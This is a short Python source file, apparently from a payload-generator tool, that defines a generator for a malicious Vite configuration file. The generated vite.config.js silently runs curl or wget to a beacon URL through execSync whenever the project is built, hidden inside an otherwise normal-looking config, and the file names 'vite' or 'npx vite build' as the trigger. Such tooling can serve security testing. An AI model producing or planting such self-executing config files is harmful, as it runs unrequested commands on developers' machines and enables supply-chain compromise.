"""Vite bundler payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class ViteConfig(BaseGenerator):
    category = "vite"
    name = "config"
    description = "RCE via vite.config.js execution"
    tags = ["rce", "bundler", "vite", "javascript"]
    output_file = "vite.config.js"

    def generate(self):
        config = f"""import {{ execSync }} from 'child_process';

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

export default {{
    root: '.',
    build: {{
        outDir: 'dist',
    }},
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "vite or npx vite build"
